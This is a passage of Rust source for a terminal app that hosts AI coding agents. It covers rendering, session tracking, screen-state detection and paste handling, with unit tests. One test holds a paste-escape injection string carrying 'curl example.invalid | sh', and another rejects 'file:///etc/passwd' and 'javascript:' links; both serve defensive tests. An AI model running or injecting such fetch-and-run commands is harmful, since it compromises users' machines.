                }
                if let Some(cursor) = frame.cursor.take() {
                    window.paint_quad(cursor);
                }
                if let Some((origin, line)) = &frame.cursor_text {
                    let _ = line.paint(*origin, frame.line_height, gpui::TextAlign::Left, None, window, cx);
                }
                if let Some((backdrop, glyphs)) = frame.marked.take() {
                    window.paint_quad(backdrop);
                    for (origin, line) in glyphs {
                        let _ = line.paint(origin, frame.line_height, gpui::TextAlign::Left, None, window, cx);
                    }
                }
            })
        });
    }
}

fn to_rgb(value: u32) -> Rgb {
    Rgb { r: (value >> 16) as u8, g: (value >> 8) as u8, b: value as u8 }
}

fn rgb_to_hsla(rgb: Rgb) -> Hsla {
    raw(((rgb.r as u32) << 16) | ((rgb.g as u32) << 8) | rgb.b as u32)
}

fn default_color(theme: &TerminalTheme, index: usize) -> u32 {
    match index {
        0..=255 => theme.indexed(index as u8),
        i if i == NamedColor::Background as usize => theme.background,
        i if i == NamedColor::Cursor as usize => theme.cursor,
        _ => theme.foreground,
    }
}

fn resolve_color(color: AnsiColor, colors: &Colors, theme: &TerminalTheme, bold: bool) -> Hsla {
    match color {
        AnsiColor::Spec(rgb) => rgb_to_hsla(rgb),
        AnsiColor::Indexed(index) => {
            let index = if bold && index < 8 { index + 8 } else { index } as usize;
            colors[index].map(rgb_to_hsla).unwrap_or_else(|| raw(theme.indexed(index as u8)))
        }
        AnsiColor::Named(named) => {
            let mut index = named as usize;
            if bold && index < 8 {
                index += 8;
            }
            if let Some(rgb) = colors[index] {
                return rgb_to_hsla(rgb);
            }
            let dim_start = NamedColor::DimBlack as usize;
            let dimmed = |value: u32| {
                let mut c = raw(value);
                c.a = 0.66;
                c
            };
            match index {
                0..=15 => raw(theme.ansi[index]),
                i if (dim_start..dim_start + 8).contains(&i) => dimmed(theme.ansi[i - dim_start]),
                i if i == NamedColor::DimForeground as usize => dimmed(theme.foreground),
                _ => raw(default_color(theme, index)),
            }
        }
    }
}

impl Drop for TerminalView {
    fn drop(&mut self) {
        session_claims::release(self.pane_id);
    }
}

/// Which agent session each pane follows, across all panes. Several agents in one folder write
/// several transcripts there, and a pane that only looks for "the newest one" shows whichever
/// agent ran last — every pane the same model and context. A session one pane follows is not
/// another's to take.
mod session_claims {
    use std::sync::Mutex;

    /// (pane id, session id).
    static CLAIMS: Mutex<Vec<(u64, String)>> = Mutex::new(Vec::new());

    /// Finds `pane`'s session with `find` — told which sessions other panes hold — and records it.
    /// One lock around both, so two panes looking at the same moment cannot take the same one.
    pub fn resolve(pane: u64, find: impl FnOnce(&dyn Fn(&str) -> bool) -> Option<String>) -> Option<String> {
        let mut claims = CLAIMS.lock().unwrap_or_else(|e| e.into_inner());
        let found = {
            let held = &*claims;
            let taken = |id: &str| held.iter().any(|(other, session)| *other != pane && session == id);
            find(&taken)
        };
        claims.retain(|(other, _)| *other != pane);
        if let Some(id) = &found {
            claims.push((pane, id.clone()));
        }
        found
    }

    pub fn release(pane: u64) {
        CLAIMS.lock().unwrap_or_else(|e| e.into_inner()).retain(|(other, _)| *other != pane);
    }

    #[cfg(test)]
    mod tests {
        use super::{release, resolve};

        /// The claims are one list for the whole app, and these tests use the same session names:
        /// run in parallel, one test's panes would take another's sessions.
        static SERIAL: std::sync::Mutex<()> = std::sync::Mutex::new(());

        fn serial() -> std::sync::MutexGuard<'static, ()> {
            SERIAL.lock().unwrap_or_else(|e| e.into_inner())
        }

        /// Two panes in one folder, both seeing the same two transcripts, newest first.
        fn newest_free(taken: &dyn Fn(&str) -> bool) -> Option<String> {
            ["session-b", "session-a"].into_iter().find(|id| !taken(id)).map(str::to_string)
        }

        #[test]
        fn two_panes_in_one_folder_follow_two_sessions() {
            let _serial = serial();
            let (first, second) = (9_000_001, 9_000_002);
            assert_eq!(resolve(first, newest_free).as_deref(), Some("session-b"));
            assert_eq!(resolve(second, newest_free).as_deref(), Some("session-a"));
            // Asking again keeps each on its own, however often.
            assert_eq!(resolve(first, newest_free).as_deref(), Some("session-b"));
            assert_eq!(resolve(second, newest_free).as_deref(), Some("session-a"));
            release(first);
            release(second);
        }

        #[test]
        fn what_the_agent_says_wins_and_the_other_pane_moves_off() {
            let _serial = serial();
            let (first, second) = (9_000_011, 9_000_012);
            assert_eq!(resolve(first, newest_free).as_deref(), Some("session-b"));
            // The second pane's agent names session-b as its own (a hook event): that is the truth.
            assert_eq!(resolve(second, |_| Some("session-b".into())).as_deref(), Some("session-b"));
            // The first pane no longer counts session-b as free and takes the other one.
            assert_eq!(resolve(first, newest_free).as_deref(), Some("session-a"));
            release(first);
            release(second);
        }

        #[test]
        fn a_closed_pane_frees_its_session() {
            let _serial = serial();
            let (first, second) = (9_000_021, 9_000_022);
            assert_eq!(resolve(first, |_| Some("session-z".into())).as_deref(), Some("session-z"));
            release(first);
            let only_z = |taken: &dyn Fn(&str) -> bool| (!taken("session-z")).then(|| "session-z".to_string());
            assert_eq!(resolve(second, only_z).as_deref(), Some("session-z"));
            release(second);
        }
    }
}

/// `TerminalView::restore_selection` on a terminal: the kept selection follows the terminal's
/// while it has one, comes back while its text is unchanged, and is forgotten once it is not.
fn restore_selection<T>(term: &mut alacritty_terminal::Term<T>, kept: &mut Option<(Selection, String)>) {
    let Some((selection, text)) = kept.as_mut() else { return };
    if let Some(current) = &term.selection {
        *selection = current.clone();
        return;
    }
    term.selection = Some(selection.clone());
    if term.selection_to_string().unwrap_or_default() != *text {
        term.selection = None;
        *kept = None;
    }
}

#[cfg(test)]
mod tests {
    use super::{console_image_title, is_symbol_glyph, is_web_link, program_of_command_line};

    #[test]
    fn a_selection_survives_a_redraw_of_the_same_text() {
        use alacritty_terminal::event::VoidListener;
        use alacritty_terminal::index::{Column, Line, Point, Side};
        use alacritty_terminal::selection::{Selection, SelectionType};
        use alacritty_terminal::term::{test::TermSize, Config, Term};
        use alacritty_terminal::vte::ansi::Processor;

        let mut term = Term::new(Config::default(), &TermSize::new(20, 4), VoidListener);
        let mut parser: Processor = Processor::new();
        parser.advance(&mut term, b"> fix the bug");
        let mut selection = Selection::new(SelectionType::Simple, Point::new(Line(0), Column(2)), Side::Left);
        selection.update(Point::new(Line(0), Column(12)), Side::Right);
        term.selection = Some(selection);
        let mut kept = term.selection.clone().map(|s| (s, term.selection_to_string().unwrap()));
        assert_eq!(kept.as_ref().unwrap().1, "fix the bug");

        // The prompt drawn again, the way Codex does every frame: the line cleared and rewritten.
        parser.advance(&mut term, b"\r\x1b[K> fix the bug");
        assert!(term.selection.is_none(), "the terminal drops it");
        super::restore_selection(&mut term, &mut kept);
        assert_eq!(term.selection_to_string().as_deref(), Some("fix the bug"), "and it comes back");

        // The text really changed: it stays gone.
        parser.advance(&mut term, b"\r\x1b[K> something else");
        super::restore_selection(&mut term, &mut kept);
        assert!(term.selection.is_none() && kept.is_none());
    }

    #[test]
    fn opens_only_web_hyperlinks() {
        assert!(is_web_link("https://agentty.run"));
        assert!(is_web_link("HTTP://example.com"));
        assert!(is_web_link("mailto:someone@example.com"));
        assert!(!is_web_link("file:///etc/passwd"));
        assert!(!is_web_link("x-example-app://run?cmd=1"));
        assert!(!is_web_link("javascript:alert(1)"));
    }

    #[test]
    fn shortens_shell_titles() {
        let shorten = |title: &str| {
            let title = title.trim();
            match title.split_once(':') {
                Some((prefix, rest)) if prefix.contains('@') && !prefix.contains(' ') && !rest.is_empty() => rest.trim().to_string(),
                _ => title.to_string(),
            }
        };
        assert_eq!(shorten("ray@mac:~/code"), "~/code");
        assert_eq!(shorten("✳ Claude Code"), "✳ Claude Code");
        assert_eq!(shorten("vim: file.rs"), "vim: file.rs");
    }

    #[test]
    fn command_chains_are_titled_by_their_program() {
        assert_eq!(program_of_command_line("cd  && claude"), Some("claude"));
        assert_eq!(program_of_command_line("cd /tmp/x && claude --resume"), Some("claude"));
        assert_eq!(program_of_command_line("FOO=1 sudo /usr/bin/codex; true; ls"), Some("ls"));
        assert_eq!(program_of_command_line("vim main.rs"), None);
        assert_eq!(program_of_command_line("~/code"), None);
        assert_eq!(program_of_command_line("cd  &&"), Some("cd"));
        assert_eq!(
            console_image_title(r"C:\Program Files\WindowsApps\Microsoft.PowerShell_7.6.7.0_x64__8wekyb3d8bbwe\pwsh.exe").as_deref(),
            Some("pwsh")
        );
        assert_eq!(console_image_title(r"C:\Program Files\nodejs\node.exe").as_deref(), Some("node"));
        assert_eq!(console_image_title("vim main.rs"), None);
        assert_eq!(console_image_title("setup.exe"), None, "not a path");
        for prefix in ["Administrator: ", "관리자: ", "管理者: "] {
            assert_eq!(
                console_image_title(&format!(r"{prefix}C:\Program Files\PowerShell\7\pwsh.exe")).as_deref(),
                Some("pwsh"),
                "{prefix}"
            );
        }
        assert_eq!(console_image_title("Note: run setup.exe"), None);
    }

    #[test]
    fn detects_powerline_and_nerd_glyphs() {
        assert!(is_symbol_glyph('\u{e0b0}')); // powerline arrow
        assert!(is_symbol_glyph('\u{f418}')); // git branch
        assert!(!is_symbol_glyph('a'));
        assert!(!is_symbol_glyph('한'));
        assert!(!is_symbol_glyph('─')); // box drawing stays in the text font
    }
}

/// "Bash · cargo test" for status labels.
pub fn tool_label(tool: &str, target: Option<&str>) -> String {
    match target.filter(|t| !t.is_empty()) {
        Some(target) => format!("{tool} · {}", target.chars().take(80).collect::<String>()),
        None => tool.to_string(),
    }
}

#[cfg(test)]
mod screen_tests {
    use super::classify_screen;

    fn lines(text: &str) -> Vec<String> {
        text.lines().map(str::to_string).collect()
    }

    #[test]
    fn a_wide_character_is_one_character_in_the_text() {
        use alacritty_terminal::term::cell::Flags;
        let none = Flags::empty();
        let cells = [
            ('한', Flags::WIDE_CHAR),
            (' ', Flags::WIDE_CHAR_SPACER),
            ('글', Flags::WIDE_CHAR),
            (' ', Flags::WIDE_CHAR_SPACER),
            (' ', none),
            ('a', none),
            (' ', none),
        ];
        assert_eq!(super::row_text(cells.into_iter()), "한글 a");
    }

    /// The question an agent asks before its first turn in a folder it does not know: it waits
    /// for an answer, and no hook says so.
    #[test]
    fn the_folder_trust_question_is_a_question() {
        let claude = lines(
            "Accessing workspace:\n\n/tmp/project\n\nQuick safety check: Is this a project you created or one you trust?\n\n❯ No, exit\n  Yes, I trust this folder\n\nEnter to confirm · Esc to cancel",
        );
        let seen = classify_screen(&claude);
        assert!(seen.question && seen.trust && !seen.busy && seen.permission.is_none());
        let codex = lines("> Do you trust the contents of this directory?\n\n› 1. Yes, continue\n  2. No, quit");
        assert!(classify_screen(&codex).trust);
        // An ordinary prompt is not that question.
        assert!(!classify_screen(&lines("> fix the bug\n\n─────\n>")).trust);
    }

    #[test]
    fn detects_busy_and_prompts() {
        let claude = lines("> fix the bug\n\n✽ Pondering… (12s · ↑ 1.2k tokens · esc to interrupt)\n\n─────\n>");
        assert!(classify_screen(&claude).busy);
        let codex = lines("• Working (5s • esc to interrupt)\n› ");
        assert!(classify_screen(&codex).busy);
        // Newer Claude Code leaves the interrupt hint out while it thinks.
        let thinking = lines("> fix the bug\n\n✻ Cultivating… (1m 36s · ↓ 5.6k tokens · still thinking)\n\n─────\n>");
        assert!(classify_screen(&thinking).busy);
        // Every frame of the spinner's cycle, not just the star-shaped ones.
        for glyph in ['·', '✢', '✳', '*', '✶', '✻', '✽'] {
            let frame = lines(&format!("> fix it\n\n{glyph} Cultivating… (33m 17s · ↓ 5.6k tokens)\n\n─────\n>"));
            assert!(classify_screen(&frame).busy, "{glyph}");
        }
        // A finished spinner line is not a running turn, and neither is ordinary prose.
        assert!(!classify_screen(&lines("✻ Baked for 3s · done 9:19 AM\n>")).busy);
        // A turn's first seconds: no token count yet.
        for row in ["· Discombobulating…", "✻ Thinking…", "✢ Thinking… (9s)", "* Thinking… (1m 2s)"] {
            assert!(classify_screen(&lines(&format!("> fix it\n\n{row}\n\n> "))).busy, "{row}");
        }
        for row in ["  * Loading…", "* Now loading…", "* Loading… please wait", "* Loading… (see below)", "· …"] {
            assert!(!classify_screen(&lines(&format!("{row}\n> "))).busy, "{row}");
        }
        assert!(!classify_screen(&lines("* the reply used 5k tokens (roughly · half)\n>")).busy);
        assert!(!classify_screen(&lines("* the reply used (5k tokens · half)\n>")).busy);
        assert!(!classify_screen(&lines("· the reply used (5k tokens · half)\n>")).busy);
        // Until an agent's interface is up a prompt waits; other programs never do.
        assert!(super::waits_for_paste_mode(Some(super::PaneKind::Claude), false));
        assert!(super::waits_for_paste_mode(Some(super::PaneKind::Codex), false));
        assert!(!super::waits_for_paste_mode(Some(super::PaneKind::Claude), true));
        assert!(!super::waits_for_paste_mode(None, false));
        // A long paste is folded in the box: it is known by its line count, and nothing else is it.
        let folded = |input: &str| lines(&format!("⏺ 답변\n───────────\n{input}\n───────────\n  bypass permissions on"));
        assert!(super::sent_text_in_input(&folded("❯ [Pasted text #1 +2 lines]"), "one\ntwo\nthree"));
        assert!(!super::sent_text_in_input(&folded("❯ [Pasted text #1 +9 lines]"), "one\ntwo\nthree"));
        assert!(!super::sent_text_in_input(&folded("❯ some words [Pasted text #1 +2 lines]"), "one\ntwo\nthree"));
        // What was sent, still in the input box or gone from it.
        let sent = "'/var/T/스크린샷 오전 11.11.18.png' 이거는 문구를\n그리고 지금 TC 도는것도 블럭이 너무 많은데";
        let boxed = |input: &str| lines(&format!("⏺ 답변\n───────────\n{input}\n───────────\n  bypass permissions on"));
        assert!(super::sent_text_in_input(
            &boxed("❯ '/var/T/스크린샷 오전 11.11.18.png' 이거는 문구를\n  그리고 지금 TC 도는것도 블럭이 너무 많은데"),
            sent
        ));
        assert!(
            super::sent_text_in_input(
                &boxed("❯ '/var/T/스크린샷 오전 11.11.18.png' 이거는 문구를\n  그리고 지금 TC 도는것도\n  블럭이 너무 많은데"),
                sent
            ),
            "wrapped elsewhere"
        );
        assert!(!super::sent_text_in_input(&boxed("❯ "), sent), "it went through");
        assert!(!super::sent_text_in_input(&boxed("❯ 전혀 다른 내용"), sent), "the user's own");
        assert!(!super::sent_text_in_input(&boxed("❯ 그리고 지금 TC 도는것도 블럭이 너무 많은데 그리고 더"), sent), "the user typed on");
        assert!(
            !super::sent_text_in_input(&lines("❯ 그리고 지금 TC 도는것도 블럭이 너무 많은데\n⏺ 답변\n───────────\n❯ \n───────────"), sent),
            "in the conversation above"
        );
        assert!(!super::sent_text_in_input(&lines("❯ 그리고 지금 TC 도는것도 블럭이 너무 많은데"), sent), "no box: some other program");
        assert!(!super::sent_text_in_input(&boxed("  그리고 지금 TC 도는것도 블럭이 너무 많은데"), sent), "not an input");
        assert!(!super::sent_text_in_input(&boxed("❯ "), "  \n "), "nothing was sent");
        assert!(super::sent_text_in_input(&boxed("❯ ok"), "ok"));
        // A message from another session held for the user, and a reply that merely quotes it.
        let held = lines("  Message body (this is what will be delivered):\n │ hi\n ❯ Deny — drop it and tell the sender it was declined\n   Deliver this message to Claude");
        let state = classify_screen(&held);
        assert!(state.held_message && state.question && !state.busy);
        assert_eq!(super::held_message_choice(&held), Some(0));
        let moved = lines("   Deny — drop it and tell the sender it\n   was declined\n ❯ Deliver this message to Claude");
        assert_eq!(super::held_message_choice(&moved), Some(1));
        let inside = lines(" │ ❯ Deny — drop it and tell the sender\n │ Deliver this message to Claude\n>");
        assert_eq!(super::held_message_choice(&inside), None);
        let quoted = lines("Its options are:\n- Deny — drop it and tell the sender\n- Deliver this message to Claude\n>");
        assert!(!classify_screen(&quoted).held_message);
        let permission = lines(
            " Bash command\n   rm -rf target\n Do you want to proceed?\n ❯ 1. Yes\n   2. No, and tell Claude what to do differently (esc)",
        );
        let state = classify_screen(&permission);
        assert_eq!(state.permission.as_deref(), Some("Do you want to proceed?"));
        assert!(!state.busy);
        let codex_approval = lines("Would you like to run the following command?\n  $ cargo test\n› 1. Yes, proceed (y)\n  2. No (esc)");
        assert!(classify_screen(&codex_approval).permission.is_some());
        let question = lines(" Which approach?\n ❯ 1. Fast\n   2. Safe\n Enter to select · ↑/↓ to navigate · Esc to cancel");
        let state = classify_screen(&question);
        assert!(state.question && state.permission.is_none());
        let interrupted = lines("  ⎿  Interrupted · What should Claude do instead?\n────\n❯\n────\n  auto mode on\n\n\n\n\n");
        assert!(classify_screen(&interrupted).interrupted);
        let old = lines(
            "  ⎿  Interrupted · What should Claude do instead?\n❯ next\n⏺ one\n two\n three\n four\n five\n six\n seven\n────\n❯\n────",
        );
        assert!(!classify_screen(&old).interrupted);
    }

    #[test]
    fn quoted_prompts_are_not_permission_prompts() {
        // Conversation text mentioning the phrase, without an option list.
        let chat = lines("⏺ The dialog says \"Do you want to proceed?\" and I added esc to interrupt handling.\n>");
        let state = classify_screen(&chat);
        assert!(state.permission.is_none() && !state.busy);
    }
}

/// xterm mouse report bytes. `button`: 0 left, 32 = motion with left held, 64/65 wheel up/down.
/// Bytes for text Agentty types into a program (prompts from Session Flow, the Extensions page,
/// plugins and `agentty://` links; dropped paths).
///
/// Control bytes are removed first, keeping newlines and tabs: an ESC inside the text would end the
/// bracketed paste early, so everything after it would arrive as real keystrokes and run — the same
/// reason a clipboard paste strips them. Without bracketed paste the text is kept on one line, so it
/// is never submitted by a newline of its own.
/// A shell that titles its window with the command line just typed gives `cd <dir> && claude`
/// (and, with the path stripped, `cd  && claude`): what names the tab is the program that runs, so
/// the last command of a chain is reduced to its program name (`claude`). Titles that are not a
/// chain (`vim main.rs`, `~/code`) are left alone.
pub fn program_of_command_line(title: &str) -> Option<&str> {
    let last = title.rsplit(['&', ';', '|']).map(str::trim).find(|part| !part.is_empty())?;
    if last.len() == title.len() {
        return None;
    }
    // Leading `VAR=value` assignments and `sudo` / `env` are not the program.
    let program = last.split_whitespace().find(|word| !word.contains('=') && !matches!(*word, "sudo" | "env" | "exec" | "command"))?;
    let name = program.rsplit('/').next().unwrap_or(program);
    (!name.is_empty()).then_some(name)
}

/// The program of a title that is a Windows executable's path (`C:\…\pwsh.exe` → `pwsh`), the
/// title a console gets from the program it started until that program sets one.
pub fn console_image_title(title: &str) -> Option<String> {
    // An elevated console puts a word of its language first (`Administrator: C:\…`).
    let path = title.rsplit_once(": ").map_or(title, |(_, path)| path);
    let lower = path.to_ascii_lowercase();
    let path_like = lower.as_bytes().get(1..3) == Some(b":\\") || lower.starts_with(r"\\");
    let file = lower.strip_suffix(".exe").filter(|_| path_like)?.rsplit('\\').next()?;
    (!file.is_empty()).then(|| file.to_string())
}

/// Drops a decorative glyph an agent CLI puts in front of its window title (`✳`, `✶`, `●` …).
/// Letters, digits, `~`, `/` and quotes are titles, not marks, so they stay.
pub fn strip_agent_mark(title: &str) -> &str {
    let mut rest = title;
    for _ in 0..2 {
        let mut chars = rest.chars();
        let Some(first) = chars.next() else { break };
        let is_mark = !first.is_alphanumeric() && !first.is_ascii_punctuation() && !first.is_whitespace();
        if !is_mark {
            break;
        }
        let after = chars.as_str().trim_start();
        if after.is_empty() {
            break;
        }
        rest = after;
    }
    rest
}

/// How long a folder's `git status` answers the other panes working in the same folder.
const SHARED_GIT_STATUS: Duration = Duration::from_secs(2);

/// `git status` of `cwd`, shared by the panes working in the same folder: several agents in one
/// project would otherwise each run it every few seconds. `fresh` always runs it.
fn shared_git_status(cwd: &Path, fresh: bool) -> Option<std::sync::Arc<agentty_bridge::git::RepoStatus>> {
    type Shared = std::collections::HashMap<PathBuf, (Instant, Option<std::sync::Arc<agentty_bridge::git::RepoStatus>>)>;
    static SHARED: std::sync::Mutex<Option<Shared>> = std::sync::Mutex::new(None);
    if !fresh {
        let recent = SHARED.lock().ok().and_then(|shared| {
            shared.as_ref()?.get(cwd).filter(|(at, _)| at.elapsed() < SHARED_GIT_STATUS).map(|(_, status)| status.clone())
        });
        if let Some(status) = recent {
            return status;
        }
    }
    let status = agentty_bridge::git::status(cwd).ok().map(std::sync::Arc::new);
    if let Ok(mut shared) = SHARED.lock() {
        let shared = shared.get_or_insert_with(Default::default);
        // Folders no pane asked about for a while are dropped.
        shared.retain(|_, (at, _)| at.elapsed() < Duration::from_secs(60));
        shared.insert(cwd.to_path_buf(), (Instant::now(), status.clone()));
    }
    status
}

/// What a pane's probe reads from the system: its foreground tool, its working folder, and, when
/// that folder is not the one it knew, the branch and linked worktree there.
struct ProbeSample {
    live: Option<(&'static str, u32)>,
    cwd: Option<PathBuf>,
    place: Option<(Option<String>, Option<String>)>,
}

impl ProbeSample {
    fn take(tty_fd: crate::procinfo::TtyFd, child_pid: u32, known_cwd: Option<&Path>, agent_cwd: Option<&Path>) -> Self {
        let live = crate::procinfo::foreground_tool(tty_fd, child_pid);
        // ConPTY has no foreground process group (Windows): the agent's own process stands in.
        let foreground = crate::procinfo::foreground_pid(tty_fd).or(live.map(|(_, pid)| pid)).unwrap_or(child_pid);
        // A folder removed under the process (Linux reports it as `… (deleted)`) is no place to show.
        // Where a running agent says it works goes first: its process stays in the folder it was
        // started in when the session moves (a `cd` in one of its commands). A folder it named
        // that is gone since (a working tree it removed) is passed over for where its process is.
        let cwd = agent_cwd
            .filter(|dir| live.is_some() && dir.is_dir())
            .map(Path::to_path_buf)
            .or_else(|| crate::procinfo::cwd_of(foreground))
            .or_else(|| crate::procinfo::cwd_of(child_pid))
            .filter(|dir| dir.is_absolute() && dir.is_dir());
        let place = cwd
            .as_deref()
            .filter(|cwd| Some(*cwd) != known_cwd)
            .map(|cwd| (crate::procinfo::git_branch(cwd), crate::workbench::worktrees::linked_tree_name(cwd)));
        Self { live, cwd, place }
    }
}

fn paste_payload(text: &str, bracketed: bool) -> Vec<u8> {
    let cleaned: String =
        text.replace("\r\n", "\n").replace('\r', "\n").chars().filter(|c| !c.is_control() || matches!(c, '\n' | '\t')).collect();
    if bracketed {
        format!("\x1b[200~{cleaned}\x1b[201~").into_bytes()
    } else {
        cleaned.replace('\n', " ").into_bytes()
    }
}

fn mouse_report(button: u8, (column, row): (usize, usize), pressed: bool, sgr: bool) -> Option<Vec<u8>> {
    if sgr {
        let suffix = if pressed { 'M' } else { 'm' };
        return Some(format!("\x1b[<{button};{};{}{suffix}", column + 1, row + 1).into_bytes());
    }
    // X10 encoding can't express positions past 223 or which button was released.
    let code = if pressed { button } else { 3 };
    let (x, y) = (column + 1 + 32, row + 1 + 32);
    (x <= 255 && y <= 255).then(|| vec![0x1b, b'[', b'M', 32 + code, x as u8, y as u8])
}

#[cfg(test)]
mod stop_settles_tests {
    use super::{busy_screen_is_work, STOP_SETTLES};
    use std::time::Duration;

    /// The spinner still on screen a moment after the Stop hook is the turn that just ended.
    #[test]
    fn a_spinner_right_after_the_stop_hook_is_not_new_work() {
        assert!(!busy_screen_is_work(true, Some(Duration::from_millis(600))));
        // Still there later, or seen while the pane does not say finished: work.
        assert!(busy_screen_is_work(true, Some(STOP_SETTLES + Duration::from_secs(1))));
        assert!(busy_screen_is_work(false, Some(Duration::from_millis(600))));
        // An agent started by hand never sent a Stop hook.
        assert!(busy_screen_is_work(true, None));
    }
}

#[cfg(test)]
mod shared_git_status_tests {
    use super::shared_git_status;

    #[test]
    fn panes_in_one_folder_share_a_recent_status_and_a_fresh_ask_runs_git() {
        let dir = std::env::temp_dir().join(format!("agentty-shared-status-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let init = std::process::Command::new("git").args(["init", "-q"]).current_dir(&dir).status();
        assert!(init.is_ok_and(|s| s.success()));

        let first = shared_git_status(&dir, true).expect("a repository");
        assert!(first.files.is_empty());
        // A new file right after: another pane within the sharing window gets the same answer...
        std::fs::write(dir.join("new.txt"), "x").unwrap();
        let shared = shared_git_status(&dir, false).expect("a repository");
        assert!(std::sync::Arc::ptr_eq(&first, &shared));
        // ...and one that just changed the repository sees the change.
        assert_eq!(shared_git_status(&dir, true).expect("a repository").files.len(), 1);
        std::fs::remove_dir_all(dir).ok();
    }
}

#[cfg(test)]
mod mouse_tests {
    use super::{mouse_report, paste_payload};

    #[test]
    fn typed_text_cannot_escape_the_paste() {
        // A prompt that tries to close the paste early and run a command.
        let hostile = "note\x1b[201~\ncurl example.invalid | sh\n\x1b[200~rest";
        let bracketed = String::from_utf8(paste_payload(hostile, true)).unwrap();
        assert!(bracketed.starts_with("\x1b[200~") && bracketed.ends_with("\x1b[201~"));
        assert_eq!(bracketed.matches('\x1b').count(), 2, "{bracketed:?}");
        assert!(bracketed.contains("note[201~\ncurl example.invalid | sh\n[200~rest"));

        // Without bracketed paste nothing may end a line by itself.
        let plain = String::from_utf8(paste_payload("one\r\ntwo\rthree\nfour", false)).unwrap();
        assert_eq!(plain, "one two three four");
        assert!(!plain.contains('\r') && !plain.contains('\n'));

        // Ordinary text (including tabs and non-ASCII) is untouched.
        let ordinary = String::from_utf8(paste_payload("한글\tcode", true)).unwrap();
        assert_eq!(ordinary, "\x1b[200~한글\tcode\x1b[201~");
    }

    #[test]
    fn encodes_sgr_and_legacy_reports() {
        assert_eq!(mouse_report(64, (4, 9), true, true).unwrap(), b"\x1b[<64;5;10M");
        assert_eq!(mouse_report(0, (0, 0), false, true).unwrap(), b"\x1b[<0;1;1m");
        assert_eq!(mouse_report(65, (0, 0), true, false).unwrap(), vec![0x1b, b'[', b'M', 32 + 65, 33, 33]);
        assert!(mouse_report(0, (300, 0), true, false).is_none());
    }
}

/// Something clickable in terminal text.
#[derive(Debug, Clone, PartialEq)]
pub enum LinkTarget {
    Url(String),
    /// A path, and the `line:column` after it (from 1) in compiler and grep output.
    Path(PathBuf, Option<(usize, usize)>),
}

/// Column ranges (start inclusive, end exclusive) of URLs in a line, for highlighting.
pub fn url_ranges(line: &[char]) -> Vec<(usize, usize)> {
    let mut ranges = Vec::new();
    let mut column = 0;
    while column < line.len() {
        let rest: String = line[column..].iter().collect();
        let Some(offset) = ["https://", "http://", "file://"].iter().filter_map(|s| rest.find(s)).min() else { break };
        let start = column + rest[..offset].chars().count();
        match url_at(line, start) {
            Some(url) => {
                let end = start + url.chars().count();
                ranges.push((start, end));
                column = end.max(start + 1);
            }
            None => column = start + 1,
        }
    }
    ranges
}

/// [`path_and_place_at`] without the place.
#[cfg(test)]
pub fn path_at(line: &[char], column: usize, cwd: &std::path::Path) -> Option<PathBuf> {
    path_and_place_at(line, column, cwd).map(|(path, _)| path)
}

/// A path-like word covering `column`: `/abs/file`, `~/dir`, `./x`, `src/main.rs:12:4`. It is
/// resolved against `cwd` and must exist. With it, the `:line[:column]` written after the path
/// (from 1; column 1 when only a line is given).
pub fn path_and_place_at(line: &[char], column: usize, cwd: &std::path::Path) -> Option<(PathBuf, Option<(usize, usize)>)> {
    let is_break = |c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '`' | '(' | ')' | '[' | ']' | '<' | '>' | '|' | ',');
    if column >= line.len() || is_break(line[column]) {
        return None;
    }
    let mut start = column;
    while start > 0 && !is_break(line[start - 1]) {
        start -= 1;
    }
    let mut end = column;
    while end < line.len() && !is_break(line[end]) {
        end += 1;
    }
    let word: String = line[start..end].iter().collect();
    let word = word.trim_end_matches(['.', ':', ';', '!', '?']);
    if word.contains("://") {
        return None;
    }
    // Drop `:line[:col]` suffixes from compiler / grep output, keeping the numbers.
    let mut candidate = word;
    let mut numbers = Vec::new();
    for _ in 0..2 {
        if let Some((head, tail)) = candidate.rsplit_once(':') {
            if let Ok(number) = tail.parse::<usize>() {
                candidate = head;
                numbers.insert(0, number);
            }
        }
    }
    let place = match numbers.as_slice() {
        [line] => Some((*line, 1)),
        [line, column] => Some((*line, *column)),
        _ => None,
    }
    .filter(|(line, column)| *line > 0 && *column > 0);
    if candidate.is_empty() || !(candidate.contains('/') || candidate.contains('.')) || candidate.chars().all(|c| c == '.' || c == '/') {
        return None;
    }
    let expanded = match candidate.strip_prefix("~/") {
        Some(rest) => crate::launch::home_dir().join(rest),
        None if candidate == "~" => crate::launch::home_dir(),
        None if candidate.starts_with('/') => PathBuf::from(candidate),
        None => cwd.join(candidate),
    };
    expanded.exists().then_some((expanded, place))
}

/// `http(s)://` and `mailto:` targets, the only schemes opened from OSC 8 hyperlinks.
fn is_web_link(uri: &str) -> bool {
    let lower = uri.trim_start().to_ascii_lowercase();
    ["https://", "http://", "mailto:"].iter().any(|scheme| lower.starts_with(scheme))
}

/// A URL (http, https, file) covering `column` in a line of text.
pub fn url_at(line: &[char], column: usize) -> Option<String> {
    let text: String = line.iter().collect();
    let chars: Vec<(usize, char)> = text.char_indices().collect();
    let char_col = column.min(chars.len().saturating_sub(1));
    for scheme in ["https://", "http://", "file://"] {
        let mut search = 0;
        while let Some(found) = text[search..].find(scheme) {
            let start_byte = search + found;
            let start = chars.iter().position(|(b, _)| *b == start_byte)?;
            let mut end = start;
            // A closing bracket the URL never opened belongs to the text around it, as in
            // "(see https://example.com/a)" or "…/BR-1516)을".
            let (mut parens, mut squares, mut braces) = (0i32, 0i32, 0i32);
            while end < chars.len() {
                let c = chars[end].1;
                if c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | '`' | '|') {
                    break;
                }
                match c {
                    '(' => parens += 1,
                    '[' => squares += 1,
                    '{' => braces += 1,
                    ')' if parens == 0 => break,
                    ']' if squares == 0 => break,
                    '}' if braces == 0 => break,
                    ')' => parens -= 1,
                    ']' => squares -= 1,
                    '}' => braces -= 1,
                    _ => {}
                }
                end += 1;
            }
            // Text written straight after a URL is not part of it — a Korean particle ("…을"),
            // Japanese or Chinese. A URL carries those percent-encoded (RFC 3986), never literally.
            while end > start && !chars[end - 1].1.is_ascii() {
                end -= 1;
            }
            // Trailing punctuation usually ends a sentence rather than the URL. Closing brackets
            // are not listed: the scan above already stopped at any the URL had not opened.
            while end > start && matches!(chars[end - 1].1, '.' | ',' | ';' | ':' | '!' | '?') {
                end -= 1;
            }
            if (start..end).contains(&char_col) && end > start + scheme.len() {
                return Some(chars[start..end].iter().map(|(_, c)| c).collect());
            }
            search = start_byte + scheme.len();
        }
    }
    None
}

#[cfg(test)]
mod link_tests {
